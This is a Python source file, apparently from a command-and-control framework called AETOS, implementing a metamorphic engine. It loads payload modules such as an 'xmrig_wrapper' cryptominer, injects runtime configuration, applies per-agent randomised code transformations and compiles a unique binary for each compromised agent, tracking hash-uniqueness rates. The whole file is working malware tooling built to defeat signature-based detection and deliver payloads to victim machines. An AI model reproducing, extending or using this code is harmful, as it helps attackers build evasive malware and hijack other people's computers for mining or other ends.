"""
AETOS C2 — Metamorphic Engine Core
────────────────────────────────────
Orchestrates the full metamorphic payload generation pipeline:
  1. Load module source code
  2. Apply configurable transformations
  3. Compile into a unique binary
  4. Return the encrypted payload for delivery
"""

import os
import hashlib
import logging
from pathlib import Path
from typing import Optional, Tuple, List, Dict

import config
from .transforms import TransformPipeline
from .compiler import OnTheFlyCompiler

logger = logging.getLogger("aetos.metamorphic")


class MetamorphicEngine:
    """
    Core metamorphic engine. Takes module source code, applies transformations,
    and produces a unique compiled binary for each request.
    """

    def __init__(
        self,
        modules_dir: str = None,
        intensity: float = None,
        compiler: str = None,
    ):
        self.modules_dir = Path(modules_dir or config.MODULES_DIR)
        self.intensity = intensity or config.TRANSFORM_INTENSITY
        self.compiler = OnTheFlyCompiler(compiler=compiler)
        
        # Statistics
        self._total_generated = 0
        self._unique_hashes: set = set()

    @property
    def stats(self) -> dict:
        return {
            "total_generated": self._total_generated,
            "unique_hashes": len(self._unique_hashes),
            "uniqueness_rate": (
                len(self._unique_hashes) / self._total_generated * 100
                if self._total_generated > 0 else 0
            ),
        }

    def generate_payload(
        self,
        module_name: str,
        agent_id: str = "",
        extra_config: dict = None,
        additional_libs: List[str] = None,
    ) -> Tuple[Optional[bytes], dict]:
        """
        Generate a unique payload binary for a specific agent.
        
        Args:
            module_name:    Name of the module to build (e.g., "xmrig_wrapper")
            agent_id:       Agent ID (used as transformation seed context)
            extra_config:   Additional configuration to inject into the source
            additional_libs: Libraries to link
            
        Returns:
            Tuple of (binary_bytes, metadata_dict) or (None, error_dict)
        """
        metadata = {
            "module": module_name,
            "agent_id": agent_id,
            "transforms": [],
            "compile_time_ms": 0,
            "binary_hash": "",
            "binary_size": 0,
            "success": False,
        }

        # Step 1: Load module source code
        source = self._load_module_source(module_name)
        if source is None:
            metadata["error"] = f"Module '{module_name}' not found"
            return None, metadata

        # Step 2: Inject runtime configuration if provided
        if extra_config:
            source = self._inject_config(source, extra_config)

        # Step 3: Apply metamorphic transformations
        # Use agent_id as seed component for per-agent uniqueness
        seed_material = f"{agent_id}:{os.urandom(16).hex()}"
        seed = int(hashlib.sha256(seed_material.encode()).hexdigest()[:8], 16)

        pipeline = TransformPipeline(intensity=self.intensity, seed=seed)
        transformed_source = pipeline.apply_all(source)

        metadata["transforms"] = pipeline.transform_log

        # Step 4: Determine language from source
        language = "c"
        if any(kw in transformed_source for kw in ['namespace', 'class ', 'std::', '#include <iostream>']):
            language = "c++"

        # Step 5: Compile
        binary_data, result = self.compiler.compile_source(
            transformed_source,
            language=language,
            additional_libs=additional_libs or [],
        )

        if binary_data is None:
            metadata["error"] = result
            return None, metadata

        # Step 6: Record statistics
        metadata["binary_hash"] = result
        metadata["binary_size"] = len(binary_data)
        metadata["compile_time_ms"] = self.compiler.last_compile_time_ms
        metadata["success"] = True

        self._total_generated += 1
        self._unique_hashes.add(result)

        logger.info(
            f"Generated unique payload for agent {agent_id[:8]}... "
            f"[hash={result[:16]}... size={len(binary_data)} "
            f"transforms={len(pipeline.transform_log)} "
            f"compile_time={self.compiler.last_compile_time_ms}ms]"
        )

        return binary_data, metadata

    def generate_from_source(
        self,
        source_code: str,
        agent_id: str = "",
        language: str = "c",
        additional_libs: List[str] = None,
    ) -> Tuple[Optional[bytes], dict]:
        """
        Generate a payload directly from provided source code
        (without loading from the modules directory).
        """
        metadata = {
            "module": "custom",
            "agent_id": agent_id,
            "transforms": [],
            "compile_time_ms": 0,
            "binary_hash": "",
            "binary_size": 0,
            "success": False,
        }

        seed_material = f"{agent_id}:{os.urandom(16).hex()}"
        seed = int(hashlib.sha256(seed_material.encode()).hexdigest()[:8], 16)

        pipeline = TransformPipeline(intensity=self.intensity, seed=seed)
        transformed = pipeline.apply_all(source_code)
        metadata["transforms"] = pipeline.transform_log

        binary_data, result = self.compiler.compile_source(
            transformed,
            language=language,
            additional_libs=additional_libs or [],
        )

        if binary_data is None:
            metadata["error"] = result
            return None, metadata

        metadata["binary_hash"] = result
        metadata["binary_size"] = len(binary_data)
        metadata["compile_time_ms"] = self.compiler.last_compile_time_ms
        metadata["success"] = True

        self._total_generated += 1
        self._unique_hashes.add(result)

        return binary_data, metadata

    def list_modules(self) -> List[Dict]:
        """List available payload modules."""
        modules = []
        if not self.modules_dir.exists():
            return modules

        for entry in self.modules_dir.iterdir():
            if entry.is_dir():
                # Multi-file module
                source_files = list(entry.glob("*.c")) + list(entry.glob("*.cpp"))
                if source_files:
                    total_size = sum(f.stat().st_size for f in source_files)
                    modules.append({
                        "name": entry.name,
                        "type": "multi-file",
                        "files": len(source_files),
                        "total_size": total_size,
                    })
            elif entry.suffix in ('.c', '.cpp'):
                modules.append({
                    "name": entry.stem,
                    "type": "single-file",
                    "files": 1,
                    "total_size": entry.stat().st_size,
                })

        return modules

    def verify_setup(self) -> dict:
        """Verify the metamorphic engine is properly configured."""
        return {
            "compiler_available": self.compiler.verify_compiler(),
            "modules_dir_exists": self.modules_dir.exists(),
            "modules_found": len(self.list_modules()),
            "compiler": config.METAMORPHIC_COMPILER,
            "intensity": self.intensity,
        }

    # ─── Internal Methods ──────────────────────────────────────────────────────

    def _load_module_source(self, module_name: str) -> Optional[str]:
        """Load source code for a named module."""
        # Check for single-file module
        for ext in ['.c', '.cpp']:
            single = self.modules_dir / f"{module_name}{ext}"
            if single.exists():
                return single.read_text()

        # Check for multi-file module directory
        module_dir = self.modules_dir / module_name
        if module_dir.is_dir():
            # Concatenate all source files (headers first, then sources)
            headers = sorted(module_dir.glob("*.h"))
            sources = sorted(module_dir.glob("*.c")) + sorted(module_dir.glob("*.cpp"))

            combined = ""
            for h in headers:
                combined += f"// --- {h.name} ---\n"
                combined += h.read_text() + "\n\n"
            for s in sources:
                combined += f"// --- {s.name} ---\n"
                combined += s.read_text() + "\n\n"

            return combined if combined else None

        return None

    def _inject_config(self, source: str, cfg: dict) -> str:
        """
        Inject runtime configuration values into the source code.
        Replaces placeholder patterns like {{KEY}} with values.
        """
        for key, value in cfg.items():
            placeholder = "{{" + key.upper() + "}}"
            if isinstance(value, str):
                source = source.replace(placeholder, f'"{value}"')
            elif isinstance(value, bool):
                source = source.replace(placeholder, "1" if value else "0")
            elif isinstance(value, (int, float)):
                source = source.replace(placeholder, str(value))
            else:
                source = source.replace(placeholder, f'"{str(value)}"')

        return source
